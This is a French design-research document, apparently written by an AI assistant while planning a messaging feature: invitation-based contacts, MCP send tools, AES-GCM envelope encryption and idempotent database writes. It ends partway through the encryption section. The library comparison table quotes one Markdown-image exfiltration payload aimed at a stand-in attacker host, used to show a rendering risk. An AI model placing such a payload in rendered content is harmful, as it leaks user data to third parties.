# Phase 3: Envoi de brief entre contacts - Research

**Researched:** 2026-11-30
**Domain:** contacts mutuels par lien, outil MCP d'envoi de brief structuré, Vault (chiffrement d'enveloppe au repos sur Workers), notification e-mail, page web d'acceptation hors modèle, registre de crédits en ajout seul, filtrage des journaux au niveau du transport
**Confidence:** HIGH sur ce qui a été exécuté dans workerd (Vault, D1, SDK MCP, garde de console, markdown-it) ; MEDIUM sur les choix produit (seuils, durées) et sur tout ce qui dépend de la forme finale de la phase 2 (qui n'est pas encore codée) ; LOW sur le comportement de claude.ai face à des arguments longs (mesures du plan 01-07 non faites)

## Méthode de vérification (à lire d'abord)

Une copie de travail du dépôt vit dans le bac à sable de la session (`.../scratchpad/proj`, copie de l'espace de travail avec ses `node_modules`). Rien n'a été modifié dans `/home/user/ExtensionChrome` hors de ce dossier de phase. Les expériences sont des fichiers vitest jetables exécutés avec le `vitest` 5.1.2 + `@cloudflare/vitest-plugin` 1.9.2 du projet, dans un vrai workerd (D1 émulé par miniflare). Les résultats cités sont tagués `[VERIFIED: scratch workerd run]`. Les tests de la phase 1 passent dans la copie (`test/log.test.ts` : 19/19). Le code exécuté (prototypes `vault.ts`, `console-guard.ts`, DDL testé) est reproduit dans "Code Examples" ; il n'est pas dans le dépôt.

<user_constraints>
## User Constraints (from CONTEXT.md)

Aucun `CONTEXT.md` n'existe pour cette phase : le porteur a sauté `/gsd-discuss-phase`. Les contraintes ci-dessous viennent du brief de l'orchestrateur, de `.planning/STATE.md`, `REQUIREMENTS.md`, `ROADMAP.md`, du `SKELETON.md` de la phase 1, de `02-RESEARCH.md`, `02-UI-SPEC.md` et de `.claude/CLAUDE.md`. À traiter comme verrouillées.

### Locked Decisions
- Tout doit se construire et se tester en local (vitest dans workerd + `wrangler dev`) : pas de compte Cloudflare, pas de vrai Resend, pas de vrai Claude. Toute dépendance externe est injectable ou simulable.
- La phase 2 est PLANIFIÉE en parallèle et pas encore codée. Phase 3 se planifie après le code de la phase 2 ; ce document traite les décisions de `02-RESEARCH.md` / `02-UI-SPEC.md` comme le socle attendu et signale (section "Dépendances de la phase 2") tout ce qui dépend de leur forme finale.
- Props OAuth strictement `{ userId, authorizedAt }` ; `OAUTH_KV` est global (pas de région UE) : aucune donnée personnelle dedans. Identité résolue à chaque requête depuis D1 (UE).
- Journaux : métadonnées seulement, via `apps/server/src/log.ts` ; `observability.enabled: false` ; aucun `console.*` ailleurs.
- `PUBLIC_BASE_URL` vient de la configuration ; aucun hôte codé en dur.
- Pages : pas de JavaScript client dans les pages du jalon 1 ; CSP et en-têtes du `02-UI-SPEC.md` ; design system du `02-UI-SPEC.md` (section "Extension rules for phases 3-6") ; texte tiers rendu comme texte échappé dans une boîte `.untrusted`, jamais en HTML ni en Markdown.
- Exigences de la phase : CONT-01, CONT-03, SEND-01, SEND-02, SEND-03, RECV-01, RECV-02, RECV-06, SEC-01, CRED-01 (aucune autre ; RECV-03/04/05, SEC-02, SEND-04/05, RECV-07, CONT-02 appartiennent aux phases 4 et 5 mais le schéma doit les accueillir sans migration destructive).
- (CLAUDE.md) Sécurité : contacts validés uniquement, aperçu avant lecture, contenu étiqueté non fiable, zéro action automatique. Canal officiel uniquement. Confidentialité : ne pas dire « bout en bout » sur le canal connecteur (le serveur déchiffre à la lecture). Nom : pas de « Claude » dans le nom commercial.
- (CLAUDE.md) Workflow GSD : pas d'édition du dépôt hors d'une commande GSD.

### Claude's Discretion
Tout ce qui n'est pas listé ci-dessus : forme exacte des jetons d'invitation, schéma des tables, forme des arguments de `send_message`, clé d'idempotence, format d'enveloppe du Vault, politique de limitation des e-mails, seuils de taille, durée d'expiration par défaut, structure des pages. Recommandations ci-dessous.

### Deferred Ideas (OUT OF SCOPE)
Outils de lecture (`list_inbox`, `open_message`, `read_part`), enveloppe non fiable à délimiteur aléatoire, assainissement à la lecture (phase 4) ; confirmation de sortie hors modèle, plafonds d'envoi (phase 4) ; statuts livré/accepté/lu côté expéditeur, rappel, expiration effective, suppression et blocage de contact (phase 5) ; invitation par lien magique d'un non-inscrit (phase 6) ; fichiers, extension Chrome, Stripe, inbox scellée (jalon 2) ; `age-encryption`, signature de l'expéditeur Ed25519 (jalon 2, inbox scellée).
</user_constraints>

<phase_requirements>
## Phase Requirements

| ID | Description | Research Support |
|----|-------------|------------------|
| CONT-01 | Inviter un utilisateur existant par lien ; contact seulement après acceptation des deux côtés | Jeton 256 bits, haché au repos, usage unique, expiration, acceptation sur POST (jamais sur GET), confirmation de l'invitant, deux lignes `contact` créées dans un `db.batch` (section Pattern 1) |
| CONT-03 | Résolution du nom ambigu côté serveur, choix parmi des candidats, aucun outil ne liste le carnet | `find_contacts` (requête de 2 caractères minimum, 5 résultats maximum) et résolution intégrée à `send_message` qui refuse d'envoyer en cas d'ambiguïté (Pattern 2) |
| SEND-01 | « Envoie ce brief à X » depuis n'importe quelle surface, texte / Markdown envoyé | Outil `send_message` d'écriture, schéma d'arguments borné, SDK 2.4.0 vérifié (Pattern 2, Code Examples 5) |
| SEND-02 | Structure de passation (objectif, contexte, décisions, contraintes, questions ouvertes) | Cinq champs nommés dans le schéma d'entrée + titre ; sérialisation canonique Markdown versionnée (Code Examples 4) |
| SEND-03 | Reçu (identifiant, taille, SHA-256) ; renvoi sans doublon | Identifiant déterministe + `INSERT OR IGNORE` dans un lot D1 atomique, vérifié (Pattern 3, Code Examples 3) |
| RECV-01 | E-mail à l'arrivée d'un message | Boîte d'envoi `notification` écrite dans le même lot, envoyée par `waitUntil` via l'`EmailSender` de la phase 2, contenu en métadonnées seulement (Pattern 6) |
| RECV-02 | Aperçu sur une page web hors de Claude, accepter ou refuser | `GET /messages/:id` sans effet de bord, `POST` serveur avec transition conditionnelle (Pattern 5) |
| RECV-06 | Lire et copier sans connecteur | Après acceptation : texte brut dans un `<textarea readonly>` + téléchargement `.md`, « voir l'original » avec SHA-256 recalculé (Pattern 5) |
| SEC-01 | Chiffré au repos, clé par message, enveloppes multiples, jamais dans les journaux | Module Vault WebCrypto (AES-256-GCM + AAD), table `message_key` multi-enveloppes, anneau de clés versionné, garde de console (Pattern 4, 7) |
| CRED-01 | Registre en ajout seul sans blocage, compteur visible | Table `credit_ledger` avec clé unique `(kind, ref_id)`, déclencheurs de protection, compteur calculé (Pattern 8) |
</phase_requirements>

## Project Constraints (from CLAUDE.md)

- Plateforme : canal officiel uniquement (MCP distant, extension non intrusive plus tard) ; pas d'API interne de claude.ai.
- Sécurité : contacts validés, aperçu avant lecture, contenu étiqueté non fiable, zéro action automatique.
- Confidentialité : le déchiffrement côté serveur à la lecture par le connecteur est inévitable ; ne pas promettre le « bout en bout » ; formulation unique `CONFIDENTIALITY_STATEMENT_FR` (au futur en phase 1, à passer au présent quand les clés par message et l'expiration existent : voir Pitfall 12).
- UX : non technique, sans terminal ; installation en quelques clics.
- Nom : éviter « Claude » dans le nom commercial (aussi dans les e-mails : expéditeur, objet).
- Pile : TypeScript, Hono, `@modelcontextprotocol/server` 2.4.0, D1/R2/KV, zod 4.6.7 ; jamais `legacy: 'reject'` ; annotations d'outil obligatoires ; noms d'outils <= 64 caractères ; pas de promotion ni d'instructions comportementales dans les descriptions ; pas de lien de paiement dans les résultats.
- Workflow : toute modification du dépôt passe par une commande GSD.

## Summary

La phase 3 tient en quatre mécanismes et deux frontières. Mécanismes : (1) un carnet de contacts à deux lignes dirigées, alimenté par un lien d'invitation à usage unique que l'invité accepte sur un POST ; (2) deux outils MCP, `find_contacts` (lecture, bornée) et `send_message` (écriture, idempotente, brief structuré) ; (3) un Vault qui chiffre chaque brief avec une clé de données propre, enveloppée sous une clé maîtresse venue d'un secret du Worker, dans une table d'enveloppes typées ; (4) une page web de message où l'humain voit un aperçu, accepte ou refuse par POST, puis lit, copie et vérifie l'empreinte. Frontières : le registre de crédits en ajout seul et le filtrage de la console, qui rendent vrai « aucun contenu dans les journaux ».

Les faits qui structurent le plan, tous exécutés dans workerd : l'enveloppe WebCrypto suffit (AES-GCM avec données associées + enveloppement par AES-GCM, `age-encryption` n'est pas nécessaire avant l'inbox scellée) ; un lot D1 est une transaction qui annule tout en cas d'erreur, et un identifiant de message déterministe calculé depuis la clé d'idempotence rend `INSERT OR IGNORE` idempotent pour le message, ses enveloppes et sa ligne de registre à la fois ; les clés étrangères et les déclencheurs sont appliqués dans l'émulation locale ; le filtre de console fonctionne en remplaçant `console.*` au niveau du module d'entrée, y compris pour le gestionnaire d'erreur par défaut de Hono (`console.error(err)`), mais il casse l'hypothèse des tests actuels qui espionnent `console` (Pitfall 9). Le SDK MCP 2.4.0 renvoie une erreur d'argument sans recopier la valeur reçue, et réécrit en `isError` tout `structuredContent` non conforme au `outputSchema` : tous les cas « non envoyé » doivent donc être des `isError: true` sans `structuredContent`.

Deux points demandent une décision du porteur, mais une recommandation ferme est faite : la **confirmation de l'invitant** après acceptation du lien (sans elle, un lien transféré par erreur crée un contact capable d'écrire), et la **règle d'aperçu** (extrait de 600 caractères avant acceptation, texte complet et copie après). L'essentiel du risque de la phase est dans le câblage et l'intégration avec la phase 2 (liste d'autorisation du paramètre `next`, helper de test d'authentification, gabarit d'e-mail, seam de journalisation), pas dans les algorithmes.

**Primary recommendation :** Un module `vault/` WebCrypto pur (pas de dépendance nouvelle), un lot D1 unique `message + enveloppe + registre + notification` à identifiant déterministe, deux outils MCP dont aucun ne peut changer l'état d'acceptation, des pages sans JavaScript qui n'écrivent que sur POST avec contrôle d'`Origin`, et une garde de console installée avant tout autre import.

## Architectural Responsibility Map

| Capability | Primary Tier | Secondary Tier | Rationale |
|------------|-------------|----------------|-----------|
| Création / acceptation / confirmation d'une invitation de contact | API / Backend (Worker, routes Hono) | Database (D1 `contact_invitation`, `contact`) | État et jeton côté serveur ; le navigateur ne détient que l'URL |
| Résolution du destinataire (nom vers contact) | API / Backend (cas d'usage partagé) | Database | Doit rester côté serveur : le modèle ne reçoit que des candidats bornés (CONT-03) |
| Outils MCP `find_contacts`, `send_message` | API / Backend (adaptateur mince) | — | L'outil appelle le même cas d'usage `sendMessage` que le ferait une future API REST (Pattern 1 d'ARCHITECTURE.md) |
| Chiffrement / déchiffrement d'un brief | API / Backend (module Vault) | Secret du Worker (anneau de clés) | Seule frontière autorisée à toucher le clair ; le serveur déchiffre inévitablement à la lecture |
| Stockage du chiffré et de ses enveloppes | Database (D1 `message`, `message_key`) | R2 plus tard pour les fichiers | Atomicité avec le registre et la boîte d'envoi : impossible entre R2 et D1 |
| Porte d'acceptation | API / Backend (POST serveur sur page web) | Database (transition conditionnelle) | Surface hors modèle, identique sur mobile, Desktop et Claude Code (c'est une URL) |
| Aperçu, lecture, copie, vérification d'empreinte | Frontend Server (SSR `hono/jsx`) | — | Texte échappé, aucun JS, aucune image distante |
| Notification d'arrivée | API / Backend (boîte d'envoi + `waitUntil`) | External (Resend via `EmailSender`) | Découplée de l'outil : un échec d'e-mail ne fait pas échouer l'envoi |
| Registre de crédits et compteur | Database (`credit_ledger`) | Frontend Server (affichage) | Ajout seul, écrit dans le même lot que le message |
| Filtrage des journaux | API / Backend (module d'entrée, avant tout import) | — | Les bibliothèques écrivent sur `console` : seul le puits peut les arrêter |

## Standard Stack

### Core
| Library | Version | Purpose | Why Standard |
|---------|---------|---------|--------------|
| WebCrypto (natif workerd) | plateforme | AES-256-GCM, SHA-256, HKDF, aléa | `[VERIFIED: scratch workerd run]` AES-GCM avec `additionalData`, `AES-KW`, HKDF, `digest`, `getRandomValues` répondent ; 200 chiffrements de 80 Ko en 9 ms. Zéro dépendance, zéro paquet à auditer |
| `@modelcontextprotocol/server` | 2.4.0 (déjà installé) | Outils `find_contacts`, `send_message` | `[VERIFIED: scratch workerd run]` comportements d'erreur et de validation décrits en Pitfall 6 |
| `hono` + `hono/jsx` | 4.13.23 (déjà installé) | Routes et pages | Phase 1 et 2 |
| `zod` | 4.6.7 (déjà installé) | Schémas d'outils, de l'anneau de clés, des identifiants | `z.base64url().length(43)` accepté `[VERIFIED: scratch workerd run]` |
| D1 (`db.batch`) | service | Tables contacts, messages, enveloppes, registre, notifications | `[CITED: developers.cloudflare.com/d1/worker-api/d1-database/]` « Batched statements are SQL transactions. » et « it aborts or rolls back the entire sequence » ; rollback revérifié localement |

### Supporting
| Library | Version | Purpose | When to Use |
|---------|---------|---------|-------------|
| `markdown-it` | 15.0.3 (NON installé ; repli) | Rendu Markdown côté serveur si le porteur écarte la règle « texte brut » du UI-SPEC | `[VERIFIED: scratch workerd run]` tourne dans workerd ; avec `html: false` les balises `<script>` et `<img onerror>` sont échappées et `javascript:` / `data:` ne deviennent pas des liens, MAIS `![i](https://evil.example/p.png?d=SECRET)` produit un `<img src>` distant : désactiver les règles `image`, `link`, `autolink`, `html_inline`, `html_block` ou ne pas l'utiliser. `package-legitimacy check` : `OK` |
| (aucun autre) | — | — | Pas de `resend`, pas de `react-email`, pas de `age-encryption`, pas de Drizzle (décision de la phase 2 : SQL brut) |

### Alternatives Considered
| Instead of | Could Use | Tradeoff |
|------------|-----------|----------|
| AES-GCM de l'enveloppe | `AES-KW` (RFC 3394) | `[VERIFIED: scratch workerd run]` `AES-KW` est disponible, mais n'a pas de données associées : on ne peut pas lier l'enveloppe à `(message, kind, keyRef)`. AES-GCM avec AAD est préféré |
| Chiffré dans D1 (colonne BLOB) | Chiffré dans R2 | R2 ne participe pas au lot D1 : le message pourrait exister sans son chiffré (ou l'inverse). R2 reste pour les fichiers (jalon 2). Limite D1 : `"Maximum string, BLOB, or table row size"` = `"2,000,000 bytes (2 MB)"` `[CITED: developers.cloudflare.com/d1/platform/limits/]`, très au-dessus d'un brief plafonné à 20 000 caractères |
| `age-encryption` 0.3.1 | — | Pas nécessaire avant l'inbox scellée (SEAL-01). Le champ `kind` de `message_key` laisse la place à un type `device` qui contiendrait un DEK scellé par age sans migration. La signature de l'expéditeur (Ed25519) vient aussi avec SEAL-01 : en phase 3 l'identité de l'expéditeur est celle du compte authentifié, attestée par le serveur |
| Identifiant de message aléatoire | Identifiant déterministe `sha256(sender, clé effective)` | Voir Pattern 3 : c'est ce qui rend le lot idempotent sans lecture préalable fragile |

**Installation :** aucune nouvelle dépendance de production. `pnpm --filter @relay/server run types` après ajout de la variable `VAULT_KEYRING` et de la boîte d'envoi.

**Version verification :** `package-legitimacy check --ecosystem npm markdown-it marked` : `markdown-it` `OK` (15.0.3, publié 2026-10-16, 38 309 232 téléchargements/semaine, dépôt `github.com/markdown-it/markdown-it`, pas de postinstall) ; `marked` `SUS` (`too-new`, publié 2026-11-24) : non retenu.

## Package Legitimacy Audit

Aucun paquet nouveau n'est installé en production dans cette phase.

| Package | Registry | Age | Downloads | Source Repo | Verdict | Disposition |
|---------|----------|-----|-----------|-------------|---------|-------------|
| markdown-it | npm | dernière version 2026-10-16 (15.0.3) ; projet ancien | 38 309 232 / sem | github.com/markdown-it/markdown-it | OK | Facultatif, repli seulement ; non requis par le plan |
| marked | npm | 2026-11-24 | 126 535 601 / sem | github.com/markedjs/marked | SUS (`too-new`) | Non retenu |

**Packages removed due to [SLOP] verdict:** none
**Packages flagged as suspicious [SUS]:** `marked` (non recommandé, donc aucun point de contrôle à ajouter)

## Architecture Patterns

### System Architecture Diagram

```
 Claude de A (web / mobile / Desktop / Code)                       Navigateur de B (n'importe quel appareil)
   |  tools/call find_contacts / send_message                         ^ lien dans l'e-mail
   v                                                                  |
 +------------------------------ un seul Worker ------------------------------------------------------+
 | index.ts : [console-guard installé en premier import] -> OAuthProvider -> /mcp (bearer + props)      |
 |                                                                                                      |
 |  /mcp -> mcp/tools/find-contacts.ts  ─┐                                                              |
 |       -> mcp/tools/send-message.ts   ─┴─> core/send-message.ts (cas d'usage)                          |
 |             1. valider (zod, bornes, caractères) -> sérialisation canonique -> SHA-256               |
 |             2. résoudre le destinataire (contact actif, exact puis préfixe, 1 seul sinon refus)       |
 |             3. clé effective + id déterministe ; lecture : doublon ? conflit ?                       |
 |             4. Vault.seal(id, JSON) -> ciphertext + enveloppe kms                                    |
 |             5. db.batch([ message, message_key, credit_ledger, notification ]) (OR IGNORE)           |
 |             6. ctx.waitUntil(dispatchNotification) ; reçu {id, taille, sha256, compteur}             |
 |                                                                                                      |
 |  Pages (session Better Auth, phase 2) :                                                              |
 |   /contacts  POST /contacts/invitations  -> lien affiché une fois                                    |
 |   GET /invitations/:token (aucun effet) -> POST accepter | refuser                                   |
 |   POST /contacts/demandes/:id/(confirmer|refuser)  (l'invitant)                                      |
 |   /messages (reçus + compteur)   GET /messages/:id (aperçu, aucun effet de bord)                     |
 |   POST /messages/:id/accepter | refuser  (UPDATE conditionnel, Origin vérifié)                       |
 |   GET /messages/:id/original.md (après acceptation, Vault.open, SHA-256 recalculé)                   |
 |                                                                                                      |
 |  notification (boîte d'envoi) -> EmailSender (Resend | boîte de dev | boîte de test) -> B            |
 +------------------------------------------------------------------------------------------------------+
   D1 (UE) : contact_invitation, contact, message, message_key, credit_ledger, notification
   Secret : VAULT_KEYRING {current, keys{kid -> 32 octets base64url}}      KV : rien de nouveau
```

### Recommended Project Structure
```
apps/server/
├── migrations/
│   ├── 0004_contacts.sql              # contact_invitation, contact
│   ├── 0005_messages.sql              # message, message_key, notification
│   ├── 0006_credit_ledger.sql         # credit_ledger (+ index)
│   └── 0007_credit_ledger_guard.sql   # déclencheurs : fichier séparé, voir Assumption A8
├── src/
│   ├── console-guard.ts               # premier import de index.ts
│   ├── vault/ keyring.ts seal-open.ts rewrap.ts      # seule frontière autorisée à voir le clair
│   ├── core/ contacts.ts resolve-contact.ts send-message.ts message-actions.ts credits.ts notify.ts
│   ├── mcp/tools/ find-contacts.ts send-message.ts
│   ├── pages/ contacts.tsx invitation.tsx messages.tsx message.tsx
│   └── email/ templates.ts (+ message_received, contact_request)  # réutilise EmailSender de la phase 2
├── test/ vault.test.ts message-send.test.ts contacts-flow.test.ts message-page.test.ts
│        credits-ledger.test.ts log-guard.test.ts no-plaintext.test.ts tool-surface.test.ts ...
packages/shared/src/ brief.ts (schéma, bornes, sérialisation canonique, empreinte)
```
Les règles de `log.ts` s'appliquent : `ROUTE_TEMPLATES` et `routeTemplate()` reçoivent chaque nouvelle route au même moment, et `test/log.test.ts` exige un chemin d'exemple par gabarit (voir Pitfall 11).

### Pattern 1 : Contacts mutuels par lien d'invitation à usage unique (CONT-01)

**Jeton :** 32 octets aléatoires (`crypto.getRandomValues`), encodés en base64url (43 caractères). Stocké uniquement sous forme de `SHA-256` hexadécimal (`token_hash UNIQUE`) : le jeton a 256 bits d'entropie, un condensat rapide suffit, un condensat lent n'apporte rien. Le lien `${PUBLIC_BASE_URL}/invitations/<jeton>` n'est montré qu'une fois, dans la réponse du POST de création (réponse directe, `Cache-Control: no-store`, pas de redirection qui perdrait le jeton). Expiration 7 jours, au plus 10 invitations ouvertes par utilisateur `[ASSUMED]`.

**Étapes :**
1. L'invitant A (session) crée l'invitation (`state = 'open'`).
2. B ouvre le lien. `GET /invitations/:token` n'a AUCUN effet : sans session il redirige vers `/connexion?next=/invitations/<jeton>` (extension de la liste d'autorisation de `next`, voir "Dépendances de la phase 2") ; avec session il affiche l'identité vérifiée de A (e-mail) et deux boutons dans un formulaire POST. C'est ce qui rend le lien insensible aux scanners de messagerie et aux aperçus de lien (PITFALLS.md Pitfall 10, ligne 431 : `One-time token redeemed on GET` -> `Redeem on a button POST`).
3. `POST /invitations/:token/accepter` : `UPDATE contact_invitation SET state='claimed', invitee_id=?, claimed_at=? WHERE token_hash=? AND state='open' AND expires_at>? AND inviter_id<>?` ; `meta.changes === 1` sinon refus. La conditionnelle fait l'usage unique, y compris sous concurrence (`changes` premier=1, deuxième=0 `[VERIFIED: scratch workerd run]`).
4. **Confirmation de l'invitant (recommandée)** : la ligne passe à `claimed` ; A voit sur `/contacts` « Paul (paul@x) a accepté votre lien » avec Confirmer / Refuser ; `POST /contacts/demandes/:id/confirmer` écrit les DEUX lignes `contact` dans un `db.batch` et passe l'invitation à `confirmed`. Un e-mail de notification `contact_request` (e-mail vérifié de l'invité, aucun texte libre) prévient A. Raison : un lien est un porteur ; sans cette étape, un lien transféré à tort donne à un inconnu un contact actif. L'exigence dit « acceptation des deux côtés » : la création du lien par A + l'acceptation par B ne couvrent que la volonté d'être contacté par quelqu'un qui tient le lien, pas la volonté de A d'être en contact avec CETTE personne. `[ASSUMED]` : à valider par le porteur (Open Question 1).
5. Cas limites : invitation à soi-même refusée (`CHECK (inviter_id <> invitee_id)` et test) ; déjà contacts -> réponse idempotente « déjà en contact » ; jeton inconnu / expiré / consommé -> la même page 404 (pas d'oracle) ; l'invité qui n'a pas de compte se connecte par le code e-mail de la phase 2 (la connexion est aussi l'inscription), il devient donc un utilisateur existant.

**Modèle de données :** deux lignes dirigées `contact(owner_id, contact_user_id, status, created_at)` (clé primaire `(owner_id, contact_user_id)`), plus une table `contact_invitation`. Dirigé parce que le blocage (phase 5, CONT-02) est par propriétaire et que chaque côté pourra avoir son propre alias. `status IN ('active','blocked','removed')` posé maintenant ; la phase 3 n'écrit que `active`.

### Pattern 2 : Outils MCP `find_contacts` et `send_message` (CONT-03, SEND-01, SEND-02)

**Surface de la phase 3 (liste d'autorisation, testée) :** les outils de la phase 2 (`ping`, `whoami`) plus `find_contacts` et `send_message`. Aucun outil ne peut écrire `message.state` : un test énumère `tools/list` et compare à la liste attendue (RECV-03 sera la même garantie en phase 4).

**`find_contacts` (lecture seule)**
- Entrée : `{ query: string }`, 2 à 80 caractères. Aucune requête vide, aucun « tout lister ».
- Appariement (serveur) : normalisation NFKD, suppression des marques `\p{M}`, minuscules ; priorité : égalité sur l'identifiant `ct_…`, égalité sur l'e-mail complet, égalité du nom normalisé, puis préfixe de mot du nom. Contacts `status='active'` du seul appelant.
- Sortie : au plus 5 candidats `{ contactId, name, email }` + `moreMatches: boolean` ; au-delà : « trop de correspondances, précisez » sans énumérer. L'e-mail est l'identité vérifiée (Pitfall 12 de PITFALLS.md : « Echo the verified recipient »).
- Annotations : `readOnlyHint: true, destructiveHint: false, idempotentHint: true, openWorldHint: false` (même forme que `ping` `[VERIFIED: apps/server/src/mcp/tools/ping.ts:29-35]` : `title: "Ping", readOnlyHint: true, destructiveHint: false, idempotentHint: true, openWorldHint: false`).

**`send_message` (écriture)**
- Entrée (zod, tout en chaînes pour garder le texte de l'utilisateur intact) :

| Champ | Contrainte | Rôle |
|-------|-----------|------|
| `to` | 2 à 80 caractères | nom, e-mail ou `ct_…` (identifiant renvoyé par `find_contacts`) |
| `title` | 3 à 120, une seule ligne | titre court |
| `objective` | 1 à 2 000 | Objectif |
| `context` | 1 à 12 000 | Contexte |
| `decisions` | 1 à 4 000 (« Aucune » accepté) | Décisions déjà prises |
| `constraints` | 1 à 3 000 (« Aucune » accepté) | Contraintes |
| `open_questions` | 1 à 3 000 (« Aucune » accepté) | Questions ouvertes |
| `idempotency_key` | optionnel, `^[A-Za-z0-9_-]{8,64}$` | clé de rejeu |

  Total (hors titre) <= 20 000 points de code `[ASSUMED]` : les mesures réelles de fidélité des arguments (`SPIKE-LOG.md` section 3 : 5 000 / 20 000 / 50 000) ne sont PAS remplies à ce jour, donc ces bornes sont des constantes exportées de `packages/shared/src/brief.ts` à régler après le plan 01-07. Le plafond de corps du SDK est `const DEFAULT_MAX_REQUEST_BODY_SIZE = 4 * 1024 * 1024;` `[VERIFIED: @modelcontextprotocol/server/dist/index.mjs:37]` ; le gestionnaire de la phase 1 a `const MAX_BODY_BYTES = 4_194_304;` `[VERIFIED: apps/server/src/mcp/handler.ts:19]` ; le plafond du résultat d'outil (~150 000 caractères sur claude.ai) ne concerne pas ce sens d'envoi. Le vrai risque est la régénération par le modèle (lente, tronquée) : bornes basses, reçu avec empreinte, et page « ce qui est parti » côté expéditeur.
- Pourquoi des champs nommés et pas un champ Markdown unique : SEND-02 exige la structure ; le schéma la fait respecter côté serveur (un champ manquant est une erreur d'argument lisible) et la page web peut afficher des sections sans analyser du Markdown.
- Sorties :
  - Succès : `structuredContent` conforme à l'`outputSchema` `{ status: 'sent'|'duplicate', messageId, recipient:{contactId,name,email}, sizeChars, sizeBytes, sha256, sentAt, sendsTotal }` + un texte factuel d'une ligne.
  - Tous les cas « non envoyé » (aucun contact, ambigu, trop long, caractère interdit, conflit d'idempotence) : `isError: true`, texte factuel, SANS `structuredContent`. `[VERIFIED: scratch workerd run]` un `structuredContent` qui ne respecte pas l'`outputSchema` est réécrit par le SDK en `"Output validation error: Invalid structured content for tool send_x: status: Invalid option: ..."` ; un résultat `isError` sans `structuredContent` passe tel quel. Les candidats d'une ambiguïté sont écrits en lignes de texte `ct_… | Nom | e-mail` (<= 5).
- Ne rien envoyer s'il y a le moindre doute : zéro ou plusieurs contacts correspondants -> aucun message, aucune ligne de registre.
- Annotations : `readOnlyHint: false`, `destructiveHint: true`, `idempotentHint: true`, `openWorldHint: true` `[ASSUMED]` (A3). La liste de contrôle de l'annuaire dit : `readOnlyHint: true` for read-only tools, and `destructiveHint: true` for tools that modify or delete data `[CITED: claude.com/docs/connectors/building/review-criteria]` ; l'envoi modifie des données chez un tiers et ne se défait pas une fois lu ; le seul inconvénient (une demande d'approbation de plus) est voulu. `title` obligatoire, nom <= 64 caractères.
- Descriptions : décrire ce que fait l'outil, ne pas dire à Claude comment se comporter (`Describe what the tool does, and don't tell Claude how to behave.` `[CITED: claude.com/docs/connectors/building/review-criteria]`). Exemple : « Envoie un brief structuré à un contact validé de l'utilisateur. Le destinataire le reçoit sur le web et doit l'accepter avant que son Claude puisse le lire. » Pas de `instructions` serveur (le commentaire de `mcp/server.ts` l'interdit déjà). Les noms de contacts (texte écrit par un tiers) ne vont que dans les champs de données, jamais dans une description.

### Pattern 3 : Idempotence par identifiant déterministe (SEND-03, CRED-01)

Exigence de réussite 3 : « renvoyer le même message ne crée ni doublon ni seconde ligne au registre ». Le modèle peut rejouer l'appel avec la même clé (reprise de transport) ou la REGÉNÉRER (nouvelle clé pour la même demande). Les deux doivent être couverts.

- **Clé effective** = `idempotency_key` si fournie ; sinon `"auto:" + sha256hex(recipientId | contentSha256) + ":" + jourUTC(AAAA-MM-JJ)`. Un renvoi identique le même jour UTC ne crée rien ; la frontière de minuit est une tolérance connue `[ASSUMED]` (A6).
- **Identifiant de message** = `"msg_" + base64url(sha256("relay/msg/v1|" + senderId + "|" + cléEffective)[0..16])`. Il n'a pas à être secret : l'autorisation vient de la session, jamais de l'identifiant (réponse 404 identique pour « inconnu » et « pas à vous »).
- **Lot** : `message`, `message_key`, `credit_ledger`, `notification` tous en `INSERT OR IGNORE` avec des clés primaires / uniques dérivées de l'identifiant. `[VERIFIED: scratch workerd run]` trois lots identiques d'affilée : 1 message, 1 enveloppe, 1 ligne de registre ; `meta.changes` du doublon = `0,0,0` contre `1,1,1` pour un nouveau ; une clé `(sender_id, idem_key)` déjà prise avec un autre identifiant est ignorée sans erreur (`changes = 0`).
- **Avant le lot** (lecture de la ligne par identifiant) : existante et même `content_sha256` -> `status: 'duplicate'` sans rien écrire ; existante et empreinte différente -> `isError` « clé d'idempotence déjà utilisée pour un autre contenu ». **Après le lot** : relire et comparer l'empreinte (couvre la course de deux appels simultanés de contenu différent).
- **Atomicité** : `[VERIFIED: scratch workerd run]` un lot dont la 3e instruction viole `UNIQUE(kind, ref_id)` laisse 0 ligne `message` (`m_rb rows after failed batch=0`) : la transaction est annulée en entier.
- **Corollaire pour la phase 5** : l'expiration doit « déchiffrer-détruire » (mettre `ciphertext` à NULL et supprimer les `message_key`), pas supprimer la ligne `message` ; sinon une clé d'idempotence réutilisée retrouverait le même identifiant, et son `INSERT OR IGNORE` de registre serait ignoré (envoi sans ligne de registre). La ligne de métadonnées sert aussi à afficher « expiré » à l'expéditeur.

### Pattern 4 : Vault, chiffrement d'enveloppe à enveloppes multiples (SEC-01)

- **Frontière unique** : seul `src/vault/` appelle `crypto.subtle.encrypt/decrypt` sur du contenu. Le reste du code manipule `{ciphertext, wraps}`. Interface : `seal(ring, messageId, plaintext) -> { ciphertext, wraps[] }`, `open(ring, messageId, ciphertext, wraps) -> string`, `rewrap(ring, messageId, wraps) -> KeyWrap`.
- **Contenu** : clé de données (DEK) AES-256 aléatoire par message, IV 96 bits aléatoire, `additionalData = "relay/content/v1|" + messageId`, stocké `iv || ct+tag` (surcoût 28 octets). **Enveloppe `kms`** : DEK chiffrée par la clé maîtresse (KEK) en AES-GCM, `additionalData = "relay/wrap/v1|" + messageId + "|" + kind + "|" + keyRef`. `[VERIFIED: scratch workerd run]` : l'échange d'un chiffré ou d'une enveloppe entre deux messages échoue au déchiffrement (la liaison par AAD fonctionne).
- **Table d'enveloppes** `message_key(message_id, kind, key_ref, wrapped BLOB, created_at)` clé primaire `(message_id, kind, key_ref)`. `kind` n'a PAS de `CHECK` sur une liste (seulement `length BETWEEN 1 AND 16`) : l'ajout de `grant` / `device` en phase 9 est une écriture de lignes, pas une migration (changer un `CHECK` SQLite impose de reconstruire la table). Le code valide `kind` par zod. La phase 3 n'écrit que `kms`. Les colonnes que l'inbox scellée ajoutera (signature, clé publique de l'expéditeur) seront des `ALTER TABLE ADD COLUMN` nullable : additif.
- **Anneau de clés** : un secret `VAULT_KEYRING` = JSON `{"current":"k1","keys":{"k1":"<32 octets base64url>"}}`, validé par zod (`current` doit exister, clés de 43 caractères base64url) et fail-closed au premier usage (comme `identity.ts`). KEK importée non extractable, mise en cache par isolate. Génération : `crypto.getRandomValues(new Uint8Array(32))`.
